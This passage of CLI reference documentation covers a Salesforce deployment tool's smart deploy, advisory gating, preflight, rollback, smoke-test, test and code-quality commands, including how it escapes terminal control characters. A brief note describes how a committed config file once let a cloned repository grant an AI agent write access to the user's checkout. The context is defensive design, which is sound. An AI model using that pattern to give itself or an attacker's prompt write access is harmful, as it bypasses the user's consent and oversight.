- The live progress `sf` streams while the job runs: its stage display (the status, the component and test counters, the line that names the API version) and the lines a deploy provider prints as it checks its components. The run reports only when `sf` returns.
- What `sf` prints only with flags a smart deploy never passed: with `--verbose`, each passing test, the Apex code coverage of each class and the metadata replacements table; with `--coverage-formatters` or `--junit`, the lines that say where those reports were written.
- After a real deploy run with `--json` (not a validation; the file list is then titled **Deployed Source**): the next-step table `sf` prints for compute apps. Without `--json` a real smart deploy prints `sf`'s own output, not these lines.
- `sf`'s closing lines (`Successfully validated the deployment (<id>).` with its `sf project deploy quick` hint, or `Dry-run complete.`). sfdt prints its own: `Validation succeeded — no changes applied.`, the job id and, for a production validation that ran tests, the quick-deploy command above.
- After a failed `sf project deploy validate`, whatever its JSON leaves out. This is the one case where the JSON holds less than `sf`'s own output: `sf` returns the job id and its message (each coverage warning, each failed component as `Error in <name> - <problem>`, the count of component errors, each failed test as `Class.method - message`), without the component type, the stack traces, the test summary (passing, failing, total, time), the deleted files, the operations, notifications and deploy extensions, or the deploy URL. sfdt prints that message and the command that shows each failure in full:

```text
  For each component and test failure with its stack trace: sf project deploy report --job-id 0Af... --target-org prod
```

<a id="control-characters-in-what-sf-reports"></a>**Control characters in what `sf` reports.** A name, a path or a message in `sf`'s JSON can hold any character. These are the characters sfdt does not pass on as they are from what `sf` reported, on stdout or stderr, with or without `--json`: the C0 control characters (escape, carriage return, bell, backspace, NUL, tab and line feed among them), DEL, the C1 control characters (U+0080 to U+009F), the line and paragraph separators (U+2028, U+2029) and the bidirectional embeddings, overrides and isolates (U+202A to U+202E, U+2066 to U+2069). In a line sfdt prints, each is shown in a visible form instead: `\n`, `\r`, `\t`, `\x1b` (two hexadecimal digits) or `\u202e` (four). The points below name what is treated differently: a line break between the lines of a text or of `sf`'s own output stays a line break, the white space around each line of a text is dropped, a colour code in `sf`'s own output is dropped, the `--json` document writes each as a JSON escape, and a real smart deploy without `--json` and without `--ai-fix` prints nothing of `sf`'s itself (`sf` writes to the terminal). So in a line sfdt prints, an escape sequence in a file name of `sf`'s JSON cannot clear the screen or set the window title, and a line break in it cannot start a line of its own.

- A field that holds one value (a file's state, type, name and path, a component or test name, an operation's provider, operation and status, a notification code, a deploy extension's type and status, the deploy URL) stays on one line: a line break in it is printed as `\n`.
- A text that may have several lines (`sf`'s message and error message, a component problem, a test failure message and its stack trace, a coverage warning, an operation note, a notification, a failed extension's message, a warning, a suggestion) keeps its line breaks (LF or CRLF). The white space around each line and the empty lines are dropped, each line is cleaned as above, and every line after the first is indented by four spaces. sfdt writes its own lines (a section title, the test summary, a list item) with none or two spaces before their text; the terminal shows every line of `report` two spaces deeper. So in `report` a line four spaces deep is the rest of the text above it, with one exception: a list item is two spaces and then a value `sf` sent (a state, a type, a name, a provider, a code), kept as sent, so a value that itself starts with two spaces or more puts the item as deep. A text that stands under no line of sfdt's own starts behind a label, so its first line starts with the label and not with `sf`'s words: `sf: ` before `sf`'s message and error message, `sf warning: ` before a warning, `sf coverage warning: ` before a coverage warning, `Try this: ` before a suggestion. When the `sf` call failed, the envelope's `failure` and `message` are fields, not lines, and carry no label and no indent: they hold `sf`'s message when it sent one, else its error message, cleaned line by line with a line break between the lines; when it sent neither, they hold one line of sfdt's own (`Deploy failed with N component error(s): ...`, `Deploy failed with N test failure(s): ...`, or `Smart deploy failed.`).
- The `--json` envelope keeps both: `details` holds every text exactly as `sf` sent it, while `report` and `failure` (and so the `message` of an error envelope) hold the cleaned text. Two texts in `details` are derived, not sent, and each has `sf`'s own text beside it. One is `componentFailures[].problem` when the failures are read from `sf`'s failed `files`, which happens when `sf` sent no failure in `details.componentFailures`: when the file's `lineNumber` (and its `columnNumber`, if it has one) is a whole number, it is `error` with ` (L:C)` removed from its end, L being that line number and C that column number (nothing when the file has none), and an `error` that does not end so is kept whole; a file without a line number keeps `error` whole. `error` beside it is as sent. The other is `testFailures[].name`, the class and the method joined by a dot (the one of the two `sf` sent when it sent only one, `null` when it sent neither); `className` and `methodName` beside it are as sent. A text `sf` did not send, sent empty or sent as white space only is `null`, and so is a value that is not a text where one is expected; any other text is kept whole, the space around it included. In four places the entry is left out instead of carried with a `null`: a warning or a suggestion that is such a text (`warnings`, `actions`), a coverage warning whose message is (`coverageWarnings`), a deploy extension whose type is (`extensions`). (A warning or a suggestion is a text, or an object whose `message` is its text. An entry of any other list that is not an object is left out too.) `line`, `column` and `tests.timeMs` are numbers (a numeric string is read as its number), or `null` when `sf` sent no number; `tests.passing`, `tests.failing` and `tests.total` are numbers, `0` when `sf` sent none. `tests` itself is `null` unless `sf` reported `runTestsEnabled: true` or a test total above 0; with `runTestsEnabled: true` and no test counted it is an object whose three counts are `0`, and a line that starts `Tests: 0 passing, 0 failing, 0 total` is printed. In the document on stdout every one of these characters in a value is a JSON escape (`\u001b`, `\u009b`, `\u202e`), in `details` too: the only ones the document holds raw are the line breaks between its own lines (it is written indented), and a JSON parser reads each text back with the same characters. The same holds for every sfdt command that writes its `--json` output as this sf-style envelope. The VS Code **SFDT Results** channel shows `report`.
- `sf`'s own stderr and a stdout of `sf`'s that sfdt cannot read as its JSON, which sfdt passes on when it runs `sf` with `--json`, and `sf`'s own output, which a real smart deploy with `--ai-fix` and without `--json` captures and then prints, keep their lines; colour codes (an escape, `[`, digits and semicolons, `m`) are dropped and any other control character is shown the same way. A real smart deploy without `--json` and without `--ai-fix` lets `sf` write to the terminal itself. Two error messages of the smart path are shown the same way, because they can hold what another program wrote: `Deployment failed: ...` in a run without `--json` (a failed git command, for example; with `--json` that message is the envelope's `message`, escaped like the rest of the document) and `Could not post PR comment: ...`. The `Preflight failed — aborting deploy: ...` line is cleaned the same way, and it holds none of the preflight script's output: after a script that exits with a code other than 0 it reads `Preflight failed — aborting deploy: Script "ops/preflight.sh" exited with code N`. The script's own output is not cleaned: the script writes to the terminal itself, and with `--json` sfdt passes its stdout on to stderr when the script has ended, without cleaning it.
- `--ai-fix` gives the AI cleaned text, never the raw one. The text is the first of these that is not empty: `sf`'s captured output (only a real smart deploy without `--json` captures it); the lines sfdt printed for the failure (`sf`'s message and the `report` lines) followed by `sf`'s stderr, or the one of the two there is; `sf`'s stdout; the error message of the failed `sf` call. `sf`'s captured output is rearranged so that a prompt that takes only its first part keeps the failures: from the first failure table on, then `sf`'s stderr, then the progress above the table; without a failure table it stays as printed, or, when it is longer than one prompt takes, `sf`'s stderr comes first. The text is then cleaned as `sf`'s own output is in the point above. In the write loop the first turn gets that text, and each later turn gets what the re-validation before it printed, in the same order (when it printed nothing, the error message of that `sf` call), cleaned the same way. A text that cleaning leaves empty (one made only of colour codes) is replaced where there is something to replace it: the explanation is given `sf`'s stdout, its stderr and the error message of the call, cleaned, and a later turn of the write loop keeps the text of the turn before; the first turn of the write loop gets the empty text. Every prompt also goes through sfdt's redaction of tokens and secrets before it is sent. (With a CLI provider the text is an argument of the AI CLI's command line, where a NUL would fail the call.)
- The AI step of `--ai-fix` does not decide how the deploy went. In each of the three cases below the run keeps the deploy's own exit code, and a `--json` run keeps its envelope with `data`. What sfdt prints when the AI step did not work depends on how it failed:
  - **The AI step throws an error.** That is what happens when the call is refused before the AI CLI starts: a NUL in the project's own `deploy-error` prompt (used only with `SFDT_ALLOW_UNSAFE_CONFIG=1`), for example. sfdt prints one line about it, `The AI step of --ai-fix failed (<cause>); the deploy result is unchanged.`, and a `--json` run also carries that line in the envelope's `warnings`. `<cause>` is the error's name, then the first line of its message (of `originalMessage` when the error has one), that line cut after 120 characters with a `…` and the whole cleaned like a one-value field; it is `unknown error` when the error has neither. For a NUL it is `TypeError: Arguments cannot contain null bytes ("\0")`, without the argument (the prompt) that the error quotes after it.
  - **The AI CLI exits non-zero or is killed, cannot be started, or is given a prompt too long for one argument.** The explanation prints the reason after its `AI Deploy-Error Analysis` title, as a warning that starts `The AI provider failed: `, and a `--json` run also carries it in `warnings`. The write loop does not look at how the call ended: it prints no line about it and adds nothing to `warnings`. It re-validates after the turn all the same and, while the validation still fails, ends with `AI agent could not fix the errors within N turn(s) — review the changes it made.` An `http` provider that answers with an error is treated as in the explanation above; an answer that is empty or cut off is a warning too.
  - **The AI CLI is not installed** (its `--version` does not exit 0). The explanation is skipped with `AI features unavailable — skipping deploy-error explanation.`, the line it also prints when `features.ai` is off. The write loop prints, at each turn, the line that names the provider's CLI (`... CLI is not installed or not in PATH. ...`), re-validates and, while the validation still fails, ends with the `could not fix` line above. Nothing is added to `warnings`.

Every line sfdt prints for a row of the table above, except `sf`'s message, is in the `--json` envelope as `report`; the message is in `failure`, and what the lines are built from is in `details`. The VS Code **SFDT Results** channel shows `report`. After a failed validation or `--json` run these lines, `sf`'s message first and then the failures, are also what `--ai-fix` reads. One AI prompt takes the first 12,000 characters of the text it is given, and when the text is longer the prompt ends with a line that says how many characters were left out.

<a id="deploy-advisories"></a>**Deploy advisories.** Salesforce can return advisories with a deploy or validation (`DeployNotification`, for example `ApexApiVersionRetirement` for Apex saved at a retiring API version); `sf` prints them as a "Notifications" table. With `--pr-comment`, `--notify`, or a non-empty `deployment.advisories.failOn`, the smart deploy reads the advisories of its own job from `sf project deploy report --job-id <id> --json`, uses the report only when it is that job and the job has finished, and adds them to the PR comment and the notification message. It never reads `--use-most-recent`: the Salesforce CLI keeps one deploy cache for every project and org on the machine, so the most recent job can be another one's. Without those options the run reads no advisories.

How the run gets its job id, and what you see:

- **A real deploy** starts with `sf project deploy start --async --json`, which returns the job id. sfdt prints the id and any CLI warnings, then runs `sf project deploy resume --job-id <id>` in your terminal, so the progress, the result tables, the coverage warnings and the wait time (33 minutes) are the CLI's own. The display is titled "Resuming Deploy", and the CLI's line that names the API version is not shown. If the start fails (a source conflict, no access to the org), sfdt prints the CLI's error, the conflicting components and the suggested actions. With `--json` it is one `sf project deploy start --json` call instead, and the job id comes from its result.
- **A validation** (`--dry-run`) runs the same `sf` command and prints the same lines as without the options (see "What a smart validation shows" above); the job id comes from the CLI's JSON. It is never resumed, because `resume` would record a passing validation as deployed in the source tracking of an org that uses it.

With `--ai-fix` as well, sfdt also reads the output of `resume` for the AI. In a terminal its progress is then printed line by line, as the CLI does in CI, instead of redrawn in place.

When the CLI stops waiting before the job ends, the run fails, and a run that reads advisories (with `--pr-comment`, `--notify` or a non-empty `failOn`) says how to follow the job in two cases:

- **The run has the job id, and the `sf project deploy report` it runs for that id says the job has not finished** (`done: false`). For a deploy without deletions the advice is `sf project deploy resume --job-id <id>`, for a validation without deletions `sf project deploy report --job-id <id>`. When the delta deletes a component it is the org's Setup, under Deployment Status: `report` and `resume` open the delta's `destructiveChanges.xml` again, and sfdt removes that file when the run ends.
- **`sf` gave no job id, and the error message in its JSON says that the client or the command has timed out.** That is what the CLI's JSON holds when it stops waiting for a validation or for a deploy with `--json`. No report is run, and the advice is Deployment Status.

When the report cannot be read for any other reason (the call fails or prints no JSON, for example), sfdt does not say how to follow the job: it gives only the reason the gate failed or, with `failOn` empty, a warning that the advisories could not be read.

A deploy or validation that Salesforce rejects exits 1, whatever its error text says.

Codes listed in `deployment.advisories.failOn` (`"*"` for any) fail the run with exit code 1; the default `[]` gates nothing. A configured gate fails closed: when `failOn` lists something and the report cannot be read (`sf` gave no job id, the `sf` call fails, prints no JSON, prints something that is not a deploy result, reports another job, or reports a job that has not finished), the run fails with exit code 1 and the reason, because a gate that cannot see the advisories cannot say none are blocking. A failed gate makes the run's reported outcome a failure, the same as its exit code, even when Salesforce completed the deploy or validation: `--notify` sends `deploy-failure`, not `deploy-success`, and the message says that Salesforce completed the deploy and the metadata is in the org (or completed the validation, with no changes applied) but the advisory gate failed, naming the blocking codes or saying the deploy report could not be read. `logs/deploy-summary-latest.json` keeps the run's `org`, and what `sfdt preflight` gates on: `jobId`, `jobOrg` and `jobAdvisories` (the job id again, `readAt`, `complete`, the advisories `found`, and a `reason` when they could not be read). A run with one of the options above saves its own job and what it read of it, or a `null` job when it got no id; a run without them, or one that stops before it calls `sf project deploy`, keeps what is already saved. After a failed gate the file has `ok: false`, `salesforceOk: true` and `advisoryGate` (`failed`, `unread`, and the `blocking` codes), and the PR comment, from `--pr-comment` or `sfdt pr comment --type deploy`, is headed `completed, advisory gate failed` instead of `passed` and names the blocking codes or the unread report. With `--json` such a run is an error envelope: its message is the gate's reason, `data.ok` is `false`, `data.salesforceOk` is `true`, and no quick deploy is offered. When Salesforce rejected the run, it is reported as failed as before, and a gate that failed too is named as well. With `failOn` empty an unreadable report only prints a warning, and the PR comment and notification say the advisories could not be read. `sfdt preflight` applies the same gate. The Release Hub (`sfdt ui`) reads the advisories of a validation by the job id the validation prints (`Validation Job ID`), shows them under the run's output, and keeps them in `logs/deploy-history.json`; a deploy, a quick deploy or a failed validation prints no job id of its own, so its advisories are shown as could not be read rather than another run's.

The bounded coding-agent auto-fix loop is **default-off**. It requires `SFDT_ALLOW_AI_WRITE=1` in your
environment (CLI providers only), and re-validates via a dry-run each turn — it never deploys.

> The grant used to be `ai.agent.enabled` + `ai.agent.allowWrite` in `.sfdt/config.json`. That file is
> committed, so a cloned repo could set both and hand its own prompt an `Edit` tool in your checkout —
> two booleans in a file the attacker controls are one gate, not two. Both keys are still accepted by the
> schema and now do nothing. See [ENV-VARS](./ENV-VARS.md).

---

### sfdt preflight

Runs pre-deployment validation checks without deploying. This is the same check that `sfdt deploy` runs automatically. Run it standalone when you want to validate before committing to a deployment.

```bash
sfdt preflight
sfdt preflight --strict
```

**Options:**

| Option | Description |
|---|---|
| `--strict` | Fail on any warning, not just errors |
| `--deploy-result <file>` | Saved deploy or validate JSON (`sf project deploy validate --json > validate.json`) to read advisories from; default: the advisories `sfdt deploy --smart` saved for the default org |
| `--json` | Print one JSON envelope on stdout: `result` holds `passed`, `strict`, `counts` (`pass`, `fail`, `warn`), `checks` (each `name`, `status`, `message`) and `advisories` (`null` without an advisory gate); warnings are repeated in `warnings`. A NO-GO is an error envelope with the same fields and the raw `output` in `data`. Not with `--dry-run` |

**What it checks** (configured in `new/preflight.sh` and controlled by `.sfdt/config.json`):

- Branch naming conventions (warn or fail, depending on `preflight.enforceBranchNaming`)
- Apex tests and org-wide coverage (warn or fail, depending on `preflight.enforceTests`): with `enforceTests` on, preflight runs `sf apex run test --test-level RunLocalTests --code-coverage` against the org of the run, names that org in its output, and compares the org-wide coverage with `deployment.coverageThreshold` (default 75). A run that reports no coverage figure is a warning, not 0%. A test run the Salesforce CLI ends with the error name `NamedOrgNotFoundError` (an alias that is not signed in), `NoDefaultEnvError`, `DomainNotFoundError` or `RefreshTokenAuthError` is the warning `Apex tests skipped — org unreachable`, a NO-GO only in strict mode; a run that fails under any other name is a failure. For `sfdt preflight` (it has no `--org`) the org of the run is an `SFDT_TARGET_ORG` exported by the caller (the dashboard sets it), or else `defaultOrg`. The preflight of `sfdt deploy` tests the org the deploy that follows goes to. With `--smart` that is `--org` or else `defaultOrg`. Without `--smart` the preflight is given the same `SFDT_TARGET_ORG` as the deploy script, or none as the deploy script is; both scripts then read an `SFDT_TARGET_ORG` exported by the caller (the dashboard and the MCP deploy tools set it), or else `defaultOrg`. One case is left: when the deploy script asks for the org in its own menu (the manifest flow in a terminal), it asks after the preflight has run. The preflight has then tested the exported `SFDT_TARGET_ORG` or else `defaultOrg`, and says so (`Checking Apex tests in <org>...`); the org picked in the menu is not tested again.
- CHANGELOG.md has unreleased content (warn or fail, depending on `preflight.enforceChangelog`)

To make warnings into hard failures, set the enforcement flags in `.sfdt/config.json`:

```json
{
  "deployment": {
    "preflight": {
      "enforceTests": true,
      "enforceBranchNaming": true,
      "enforceChangelog": true
    }
  }
}
```

The preflight result is written to `logs/preflight-latest.json` and is visible in the web dashboard.

**Advisory gate.** When `deployment.advisories.failOn` lists advisory codes (`"*"` for any), preflight reads the advisories of a deploy or validation tied to this project and org, and fails when one of those codes is present. The result is the `--deploy-result <file>`, or without one the advisories that `sfdt deploy --smart` read and saved with its job in `logs/deploy-summary-latest.json` (`jobId`, `jobAdvisories`), only when that job's org (`jobOrg`) is the `defaultOrg` preflight runs for. Preflight does not ask `sf` for them again, so it also works after a delta that deletes components. Only for a summary that has a job id and no saved advisories, written before sfdt saved them, does it run `sf project deploy report --job-id <id> --json`, and it uses the report only when it is that job. The two org names are compared as written, so an alias and its username count as different orgs: use the same one for `sfdt deploy --smart --org` and `defaultOrg`. What is saved is from the last `sfdt deploy --smart` that ran `sf project deploy` with `--pr-comment`, `--notify` or a non-empty `failOn`. The next one that does replaces it when that `sf` command has ended, also when it runs against another org or cannot read its advisories. A run that stops before it calls `sf project deploy` (a git error, an invalid config such as one without `defaultOrg`, or, in a real deploy, a failed preflight step: with `--dry-run` preflight is printed, not run) saves nothing: the job saved earlier stays, and a later gated preflight uses it. There is no age limit: a later smart deploy without them does not replace it, and one whose delta is empty runs nothing and saves nothing, so it can be older than the last deploy. A gate that fails on a saved advisory names the job and when its advisories were read. Run a validation with `failOn` set to gate on the current state. It never reads the machine's most recent deploy job, which can belong to another project or org. It also fails, with the reason and what to do, when it cannot read that result: a `--deploy-result` file that is missing, not JSON, or JSON without a deploy result (`result` or `data` object, as `sf project deploy validate --json` writes it), or, with no file, no saved job for this org (no smart deploy from this project has read its advisories, the last one that did got no job id, or it ran against another org), saved advisories that are not complete (that run could not read them, or its job had not finished then; preflight does not look again) or not well formed, or, for an older summary, a report that cannot be read, is another job, or is of a job that has not finished. This is deliberate: the gate is opt-in, and once configured it never passes on a result it could not read. Run a validation with sfdt first (`sfdt deploy --smart --dry-run`, which saves the advisories it reads while `failOn` is set), or run `sf project deploy validate --json > validate.json` and pass `--deploy-result validate.json`. With the list empty (the default) it reads nothing; a `--deploy-result` given then is not read, and preflight warns that there is no gate.

```json
{
  "deployment": {
    "advisories": { "failOn": ["ApexApiVersionRetirement"] }
  }
}
```

---

### sfdt rollback

Redeploy previous manifest: deploys an archived `package.xml` from `<manifestDir>/deployed/` to a target org. The command keeps its name, but it does **not** restore earlier content and does **not** undo later deploys: a manifest only names components, so the org receives the project's current source for them, and anything deployed since stays. Real rollback of earlier content is not built yet.

```bash
sfdt rollback
sfdt rollback --org staging
sfdt rollback --manifest manifest/release/deployed/package-1.0.xml
sfdt rollback --org prod --confirm-org prod    # non-interactive production
```

**Options:**

| Option | Description |
|---|---|
| `--org <alias>` | Target org alias (defaults to `config.defaultOrg`) |
| `--manifest <path>` | Redeploy this archived manifest instead of the previous one |
| `--confirm-org <alias>` | Required when the run is non-interactive and the org is production: repeat the org alias, or the command refuses. An org that does not say it is a sandbox or scratch org (including one that cannot be asked) counts as production |
| `--dry-run` | Print which script would run (`ops/rollback.sh`), its working directory and the non-empty `SFDT_` environment variables that sfdt itself would set for it, except `SFDT_NON_INTERACTIVE` (a real run sets that one too, and passes on any `SFDT_` variable already in the environment that sfdt does not set; neither is listed), then stop. The script is not run: no manifest is chosen, a `--manifest` path is not checked, `--confirm-org` is not compared with the org, nothing is retrieved or deployed, and no rollback log is written. The project configuration is still loaded, so an invalid one still stops the command |
| `--json` | Print the outcome as a JSON envelope on stdout, in place of the header and the closing line. Success: `{ status: 0, result: { org, timestamp, dryRun, log }, warnings }`, where `log` is what the script wrote to its standard output (empty with `--dry-run`). Failure: `{ status, name, message, exitCode, warnings, data: { dryRun, log } }`, and what the script wrote is also repeated on stderr. Stdout is normally the envelope alone, but not always: with `--dry-run` the `[dry-run]` lines are printed on stdout before the envelope, and after a real run that succeeded but whose rollback log could not be written, a `Log write failed:` line is printed there before it too. A command line that the option parser rejects (an unknown option, for example) prints its error on stderr and no envelope |

**Which manifest:** candidates are the `*.xml` files under `deployed/`, newest deploy last. `*-destructiveChanges.xml` files are never candidates. The order is the commit time that archived each file (file modification time for a file git does not know); files with the same time, as in a shallow clone (`git clone --depth 1`, the `actions/checkout` default), are ordered by `sort -V` on their paths: the `.xml` suffix is ignored and the numbers in a name compare field by field, a missing field counting as lower, so `package-1.9.xml` < `package-1.9.1.xml` < `package-1.10.xml` < `package-2.0.xml` (the same for `rl-<version>-package.xml`), and `source-dir-YYYYMMDD_HHMMSS.xml` snapshots order by their timestamp. Tied files of different naming forms are ordered by name (`package-` before `rl-` before `source-dir-`), which says nothing about which was deployed later; name the manifest with `--manifest` in that case. Non-interactive runs pick the second newest.

**Which orgs need confirmation:** the org itself is asked (`sf data query` for `Organization.IsSandbox`), by the same rule as `sfdt deploy`; `sf org display` does not return it, and the local sign-in files that `sf org list` reads are not used. A sandbox and a scratch org answer `true` and need no confirmation. Every other org needs `--confirm-org` when non-interactive: an org that answers `false` (production, and also a Developer Edition org), and an org whose answer fails, is empty or does not come within 30 seconds; for that one the command prints `Could not tell whether "<alias>" is a sandbox (<reason>). Treating it as production.` on standard error, whether or not the redeploy then succeeds. An interactive run still asks `Redeploy this manifest? (y/N)`.

**Tests:** the deploy always passes an explicit `--test-level`: `NoTestRun` for a sandbox or scratch org, `RunLocalTests` for anything else (production, or an org that cannot be asked).

A manifest named with `--manifest` that is a `*destructiveChanges*.xml` file is refused.

**Backup behavior:** `deployment.backupBeforeRollback` in `.sfdt/config.json` controls whether the script retrieves the org's current copy of the manifest's components before redeploying. Default: `true`. Set to `false` to skip the backup.

---

### sfdt smoke

Runs post-deployment smoke tests against a target org to verify the deployment succeeded and core functionality is intact.

```bash
sfdt smoke
sfdt smoke --org production
```

**Options:**

| Option | Description |
|---|---|
| `--org <alias>` | Target org alias (defaults to `config.defaultOrg`) |
| `--dry-run` | Show the test engine call and the key classes that would be looked up, and run nothing |

This command is intended to be run immediately after a successful `sfdt deploy`. It does two things:

1. It runs the Apex test classes named in `SFDT_SMOKE_TESTS` or `smokeTests.testClasses` (an exported `SFDT_SMOKE_TESTS` wins) with the test engine of `sfdt test`: one `sf apex run test` call, without coverage, that waits up to 30 minutes for the tests (`sfdt test` waits 20). Each test is a `[PASS]` or `[FAIL]` line under its `FullName`; a failing test shows its `Message`, and a test Salesforce skipped (a method name the class does not have) is a `[FAIL]`. The run writes its result file to `<logDir>/smoke/test-results/` (`logs/smoke/test-results/` by default), and the files of `sf` to a `run_<timestamp>/` folder beside it. It writes nothing to `logs/test-results/`, so a smoke run never becomes the latest Apex test run that `sfdt pr comment`, the coverage line of `sfdt quality --gate`, the dashboard, the VS Code extension and the AI commands read: that stays the last run of `sfdt test`.
2. It checks the classes listed in `deployment.keyClasses` against `sf org list metadata --metadata-type ApexClass`; when that list cannot be read, the check fails as **Key class check** instead of reporting every class missing.

When no smoke classes are configured, a terminal is asked whether to run `RunLocalTests` instead. Without a terminal (CI, a pipe), or when the answer is no, the smoke tests are reported as **SKIPPED**, never as passed. The exit code is still 0, so a pipeline that has no smoke classes keeps passing; the key-class check runs all the same and fails the command when a class is missing. Each run is recorded in the run history (`logs/history.db`, type `smoke`) as `pass`, `fail` or `skipped`.

Exit codes: 0 when every check passed or the smoke tests were skipped, 1 when a test or a key class failed, 2 for a configuration error.

`scripts/ops/smoke.sh`, which this command ran before, is deprecated. It still works when called directly and prints a notice; it will be removed in a later release.

---

## Commands: Testing and Quality

### sfdt test

Runs Apex tests against the configured org using the enhanced test runner. If tests fail and AI is enabled, sfdt offers to analyze the failures automatically.

The runner makes one `sf apex run test` call. What it runs, in this order: a whole-org level (`testConfig.testLevel` or `--test-level` of `RunLocalTests` or `RunAllTestsInOrg`), else the tests of `--tests`, else the classes (`--class-names` or `testConfig.testClasses`), else the suites (`--suite-names` or `testConfig.suites`). `sf` takes classes, suites or tests, never two of them: when classes and suites are both configured the classes run and the run says that the suites were not used. A run in which no test passed or failed is a failure, for example when `--tests` names a method the class does not have: Salesforce skips such a method and `sf` exits 0.

The coverage of the run is compared with `testConfig.coverageThreshold` (75 when not set). Below it the run prints a warning and still passes, because a run of a few classes always covers little.

```bash
sfdt test
sfdt test --class-names AccountServiceTest,ContactTriggerTest
sfdt test --suite-names Nightly
sfdt test --tests AccountServiceTest.createsAccount
sfdt test --test-level RunLocalTests --org uat
sfdt test --logic                                   # Apex + Flow tests in one pass
sfdt test --logic --tests FooTest,FlowTesting.MyFlow --code-coverage
sfdt test --lwc                                      # local LWC (Jest) unit tests
```

**Options:**

| Option | Description |
|---|---|
| `--class-names <list>` | Run only these Apex test classes (comma-separated) instead of the configured ones, for this run. Forces `RunSpecifiedTests`, so a configured `testConfig.testLevel` of `RunLocalTests` or `RunAllTestsInOrg` does not run the whole org instead |
| `--logic` | Run Apex **and** Flow tests together via `sf logic run test` (Salesforce Spring '26 beta). Requires the org **"View All Data"** permission. Waits for async results (`--wait`, default 30 min). |
| `--org <alias>` | Org to run the tests in: the Apex runner's or `--logic`'s (default: `config.defaultOrg`) |
| `--suite-names <list>` | Run only these Apex test suites (comma-separated), in place of the configured classes and suites. Forces `RunSpecifiedTests` |
| `--tests <list>` | Run only these tests (comma-separated): `Class.method`, or a class name. Forces `RunSpecifiedTests`. With `--logic` the names go to `sf logic run test`, which also takes Flow tests as `FlowTesting.<name>` |
| `--test-level <level>` | `RunLocalTests` \| `RunAllTestsInOrg` \| `RunSpecifiedTests`, for this run in place of `testConfig.testLevel`. `RunSpecifiedTests` runs the configured classes or suites. A whole-org level together with `--class-names`, `--suite-names` or `--tests` is refused, and so are two of those three together. With `--logic` it is the level of `sf logic run test` |
| `--json` | Print one JSON envelope on stdout: `result` holds `org`, `passed`, `failed`, `skipped`, `failures` (each `name`, `message`) and `coverage` (`testRun`, `orgWide`, `threshold`, `belowThreshold`). `belowThreshold` is `true` when the coverage of the run is below `testConfig.coverageThreshold`; that is not an error. `testRun` and `belowThreshold` are `null` when the run reported no coverage of its own. It is an error envelope, with the same fields and the raw `output` in `data`, when a test failed, no test ran, or the results could not be read (then without counts). Apex runner only: not with `--logic`, `--lwc` or `--dry-run` |
| `--category <cat>` | For `--logic`: restrict to `Apex` or `Flow` |
| `--code-coverage` | For `--logic`: retrieve code coverage results |
| `--wait <minutes>` | For `--logic`: streaming wait timeout (default 30) |
| `--lwc` | Run the project's local LWC (Jest) unit tests. Detects a wired-up Jest runner (`@salesforce/sfdx-lwc-jest` dependency or a `test:unit` script) plus `__tests__` directories, then runs `npm run test:unit` or the `sfdx-lwc-jest` binary |

> `--logic` is a thin pass-through to `sf logic run test`. The result files go to `<logDir>/logic-results/<time>/`, and sfdt reads the number of tests from them: a run of zero tests fails unless you pass `--allow-zero-tests`. On failure (with `features.ai` enabled) sfdt offers the same AI failure analysis as the Apex runner, feeding it the captured logic-test output.

**AI behavior on failure:** If tests fail and `features.ai` is `true` and the configured AI provider is available, sfdt prompts:

```
Tests failed. Analyze failures with AI? (Y/n)
```

If you answer yes, the AI examines the test result output, identifies root causes, and suggests specific code fixes. It checks for: missing test data, SOQL governor limit violations, null pointer exceptions, and assertion failures.

An agentic provider may run `sf apex run test` and `sf apex get test` while it investigates (it is granted those two commands and read-only file tools). In a non-interactive run (no terminal on stdin, or `SFDT_NON_INTERACTIVE=true`, as in CI and the MCP tools) there is no prompt and no analysis; sfdt prints a line saying it was skipped.

Test results are written to `logs/test-results/` as JSON files and are visible in the web dashboard. A run writes one result file (`local_<timestamp>.json` for a whole-org level, `batch_1_<timestamp>.json` otherwise) and the last line it prints is the same result as one line of JSON. The files `sf` writes itself with `--output-dir` (the JUnit XML, its own result and coverage JSON and the test run id) are in `logs/test-results/run_<timestamp>/`.

In a terminal, a run of classes, suites or tests first asks: 1 runs with coverage, 2 without, 5 deletes the stored results.

**Disabling the AI offer:** Set `features.ai: false` in config to skip the prompt entirely.

---

### sfdt quality

Runs static code quality analysis and optionally generates an AI fix plan. It runs Salesforce Code Analyzer, plus the ApexGuru org-side check when the org has it.

```bash
sfdt quality                    # code analyzer + additive ApexGuru org-side check (default)
sfdt quality --severity-threshold 2            # fail on violations of severity High or worse
sfdt quality --rule-selector pmd:Security      # run these rules in place of the Recommended set
sfdt quality --target force-app/main/default/classes --config-file ci/code-analyzer.yml
sfdt quality --api67            # API v67 (Summer '26) user-mode readiness scan only
sfdt quality --test-hints       # flag @IsTest classes lacking @IsTest(testFor=...) hints
sfdt quality --apexguru         # ApexGuru org-side analysis only
sfdt quality --all              # same as plain `sfdt quality`
sfdt quality --skip-apexguru    # analyzer run without the org-side check
sfdt quality --fix-plan         # run analyzer + AI fix plan
```

**Options:**

| Option | Description |
|---|---|
| `--all` | Run `quality/code-analyzer.sh`; the same as plain `sfdt quality` |
| `--apexguru` | Run **only** the ApexGuru org-side analysis check (honours `--json`) |
| `--skip-apexguru` | Skip the additive ApexGuru check during analyzer runs |
| `--org <alias>` | Target org for the ApexGuru check (default: `config.defaultOrg`) |
| `--fix-plan` | After analysis, send the output to AI for a prioritized, file-specific fix plan |
| `--include-fixes` | Ask **Code Analyzer v5** for actionable fixes/suggestions in the scan output (`--include-fixes --include-suggestions`); the richer output feeds `--fix-plan` |
| `--output-file <path>` | Also write the Code Analyzer v5 results to a file; the format follows the extension (e.g. `.sarif` for GitHub code-scanning upload) |
| `--rule-selector <selector>` | Code Analyzer rules to run in place of its Recommended set, e.g. `pmd:Security`, `sfge` or a rule name; repeat the flag for more. Engines in preview run only when a selector names them. A selector that matches no rule gives **SKIPPED**, not a clean result |
| `--target <path>` | Scan this file, folder or glob in place of the package directories; repeat the flag for more. A relative path is read from the working directory, as a shell reads it, also when that is a subfolder of the project: in `force-app`, `--target main/default/classes` is `force-app/main/default/classes`. A comma is part of the path. sfdt itself refuses no path; Code Analyzer scans only what lies under its workspace, which is the project root, so with a target outside the project the scan does not run and is reported as SKIPPED |
